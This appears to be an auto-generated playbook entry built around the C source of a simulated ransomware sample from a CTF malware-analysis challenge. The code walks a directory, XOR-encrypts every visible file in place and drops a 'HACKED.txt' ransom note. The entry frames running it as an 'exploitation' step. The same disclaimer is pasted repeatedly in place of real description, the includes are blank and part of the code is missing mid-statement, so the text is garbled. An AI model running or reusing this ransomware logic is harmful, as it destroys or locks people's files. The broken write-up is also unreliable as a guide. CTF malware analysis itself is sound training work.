# j3ala

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6BA79E35C8360D9C`
> Repository: securinets-insat/Friendly-CTF-2024
> Original path: Malware Analysis/J3ala Ware/taskFiles/j3ala.c
> Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/J3ala%20Ware/taskFiles/j3ala.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Friendly CTF 2024
**Difficulty:** 

## Description

* DISCLAIMER:
 * This program is intended for educational purposes and legal activities only.
 * It has been designed to simulate ransomware behavior for learning, testing, 
 * and cybersecurity research (e.g., in a CTF challenge or a controlled environment).
 * 
 * IMPORTANT: 
 * DO NOT USE THIS PROGRAM TO HARM OR COMPROMISE ANY SYSTEM WITHOUT 
 * EXPLICIT PERMISSION FROM THE SYSTEM OWNER.
 * 
 * Misuse of this software to intentionally cause harm, encrypt files without 
 * consent, or for any illegal activity is strictly prohibited and punishable 
 * under applicable laws. The author assumes no responsibility for any 
 * damage or misuse caused by this software outside of legitimate and 
 * authorized scenarios.
 * 
 * Always ensure you're working in a controlled and authorized environment.

## Concept

* DISCLAIMER:
 * This program is intended for educational purposes and legal activities only.
 * It has been designed to simulate ransomware behavior for learning, testing, 
 * and cybersecurity research (e.g., in a CTF challenge or a controlled environment).
 * 
 * IMPORTANT: 
 * DO NOT USE THIS PROGRAM TO HARM OR COMPROMISE ANY SYSTEM WITHOUT 
 * EXPLICIT PERMISSION FROM THE SYSTEM OWNER.
 * 
 * Misuse of this software to intentionally cause harm, encrypt files without 
 * consent, or for any illegal activity is strictly prohibited and punishable 
 * under applicable laws. The author assumes no responsibility for any 
 * damage or misuse caused by this software outside of legitimate and 
 * authorized scenarios.
 * 
 * Always ensure you're working in a controlled and authorized environment.

## Objective

Use the documented j3ala script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- j3ala
- miscellaneous

## Tools

file

## Phases

### analysis: Review the documented script

* DISCLAIMER:
 * This program is intended for educational purposes and legal activities only.
 * It has been designed to simulate ransomware behavior for learning, testing, 
 * and cybersecurity research (e.g., in a CTF challenge or a controlled environment).
 * 
 * IMPORTANT: 
 * DO NOT USE THIS PROGRAM TO HARM OR COMPROMISE ANY SYSTEM WITHOUT 
 * EXPLICIT PERMISSION FROM THE SYSTEM OWNER.
 * 
 * Misuse of this software to intentionally cause harm, encrypt files without 
 * consent, or for any illegal activity is strictly prohibited and punishable 
 * under applicable laws. The author assumes no responsibility for any 
 * damage or misuse caused by this software outside of legitimate and 
 * authorized scenarios.
 * 
 * Always ensure you're working in a controlled and authorized environment.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: j3ala

Run the documented j3ala script with challenge-specific values.

```c
#include 
#include 
#include 
#include 
#include 
#include 
#include 

/*
 * DISCLAIMER:
 * This program is intended for educational purposes and legal activities only.
 * It has been designed to simulate ransomware behavior for learning, testing, 
 * and cybersecurity research (e.g., in a CTF challenge or a controlled environment).
 * 
 * IMPORTANT: 
 * DO NOT USE THIS PROGRAM TO HARM OR COMPROMISE ANY SYSTEM WITHOUT 
 * EXPLICIT PERMISSION FROM THE SYSTEM OWNER.
 * 
 * Misuse of this software to intentionally cause harm, encrypt files without 
 * consent, or for any illegal activity is strictly prohibited and punishable 
 * under applicable laws. The author assumes no responsibility for any 
 * damage or misuse caused by this software outside of legitimate and 
 * authorized scenarios.
 * 
 * Always ensure you're working in a controlled and authorized environment.
 */

void xor_encrypt(const char* filename) {
    FILE *file = fopen(filename, "rb+");
    if (!file) {
        perror("Failed to open file for encryption");
        return;
    }

    fseek(file, 0, SEEK_END);
    long filesize = ftell(file);
    rewind(file);

    if (filesize d_name[0] == '.') {
            continue;
        }

        if (strcmp(dir->d_name, "HACKED.txt") != 0 && strcmp(dir->d_name, "freeVbucks.exe") != 0) {
            printf("Encrypting: %s\n", dir->d_name);
            xor_encrypt(dir->d_name);
        }
    }

    closedir(d);

    FILE *hack_file = fopen("HACKED.txt", "w");
    if (hack_file) {
        fprintf(hack_file, "You're hacked! Send money to securinets Insat or forget about your silly cat files.\n");
        fclose(hack_file);
    } else {
        perror("Failed to create HACKED.txt");
    }

    printf("Encryption complete.\n");
    return 0;
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `securinets-insat/Friendly-CTF-2024`
- Path: `Malware Analysis/J3ala Ware/taskFiles/j3ala.c`
- Commit: `6535e0782a956af7a1f84f227d1c63189bc73a52`
- URL: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/J3ala%20Ware/taskFiles/j3ala.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
